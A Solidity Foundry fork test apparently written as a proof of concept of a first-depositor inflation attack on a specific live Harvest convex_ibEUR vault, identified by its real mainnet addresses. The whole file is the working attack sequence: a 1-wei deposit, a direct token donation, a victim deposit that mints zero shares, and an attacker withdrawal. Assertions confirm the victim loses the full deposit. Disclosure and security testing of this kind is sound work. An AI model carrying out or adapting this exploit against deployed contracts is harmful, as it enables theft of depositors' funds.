// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import { Test, console } from "forge-std/Test.sol";
import { VaultV2 } from "harvest/base/VaultV2.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @notice Fork test of the first-depositor inflation against the live,
/// empty Harvest convex_ibEUR vault.
contract LiveVaultForkTest is Test {
    string internal constant RPC = "https://ethereum-rpc.publicnode.com";

    // live Harvest convex_ibEUR vault and its underlying
    address internal constant LIVE_VAULT = 0x8AA055990f9Ea583f4f5C86Fa4aD57898C18Ff21;
    address internal constant UNDERLYING = 0x19b080FE1ffA0553469D20Ca36219F17Fcf03859;

    VaultV2 internal vault;
    address internal attacker = address(0xA11CE);
    address internal victim = address(0xB0B);

    function setUp() public {
        vm.createSelectFork(RPC);
        vault = VaultV2(payable(LIVE_VAULT));
    }

    function test_liveVaultIsUnseededAndVulnerable() public {
        console.log("fork block:", block.number);
        console.log("vault totalSupply:", vault.totalSupply());
        console.log("vault underlying:", vault.underlying());
        assertEq(vault.totalSupply(), 0, "vault is not unseeded");
        assertEq(vault.underlying(), UNDERLYING, "unexpected underlying");
        assertEq(vault.underlyingBalanceWithInvestment(), 0, "vault not empty");

        uint256 victimDeposit = 1000 ether;
        uint256 donation = victimDeposit + 1;

        deal(UNDERLYING, attacker, 1 + donation);
        deal(UNDERLYING, victim, victimDeposit);

        vm.startPrank(attacker, attacker);
        IERC20(UNDERLYING).approve(LIVE_VAULT, type(uint256).max);
        (bool depOk,) = LIVE_VAULT.call(abi.encodeWithSignature("deposit(uint256)", uint256(1)));
        require(depOk, "first deposit failed");
        console.log("after first deposit; attacker shares:", vault.balanceOf(attacker));
        (bool ok, bytes memory ret) = UNDERLYING.call(
            abi.encodeWithSelector(IERC20.transfer.selector, LIVE_VAULT, donation)
        );
        console.log("donation transfer ok:", ok);
        if (!ok) console.logBytes(ret);
        require(ok, "donation failed");
        vm.stopPrank();

        console.log("totalSupply after donation:", vault.totalSupply());
        assertEq(vault.totalSupply(), 1, "attacker should hold 1 share");

        vm.startPrank(victim, victim);
        IERC20(UNDERLYING).approve(LIVE_VAULT, victimDeposit);
        (bool vicOk,) = LIVE_VAULT.call(
            abi.encodeWithSignature("deposit(uint256)", victimDeposit)
        );
        require(vicOk, "victim deposit failed");
        uint256 victimShares = vault.balanceOf(victim);
        vm.stopPrank();
        console.log("victim shares:", victimShares);

        assertEq(victimShares, 0, "victim minted shares");
        assertEq(vault.balanceOf(victim), 0, "victim balance");

        console.log("attacker shares before exit:", vault.balanceOf(attacker));
        console.log("totalSupply before exit:", vault.totalSupply());

        uint256 before = IERC20(UNDERLYING).balanceOf(attacker);
        vm.startPrank(attacker, attacker);
        (bool wOk, bytes memory wRet) =
            LIVE_VAULT.call(abi.encodeWithSignature("withdraw(uint256)", uint256(1)));
        vm.stopPrank();
        if (!wOk) {
            console.log("withdraw revert data:");
            console.logBytes(wRet);
        }
        require(wOk, "withdraw failed");
        uint256 out = IERC20(UNDERLYING).balanceOf(attacker) - before;

        assertEq(out, 2 * victimDeposit + 2, "attacker redeemed everything");
        assertEq(IERC20(UNDERLYING).balanceOf(attacker), out, "attacker profit");
        assertEq(IERC20(UNDERLYING).balanceOf(victim), 0, "victim lost deposit");
        console.log("attacker initial:", 1 + donation);
        console.log("attacker final:  ", out);
    }
}
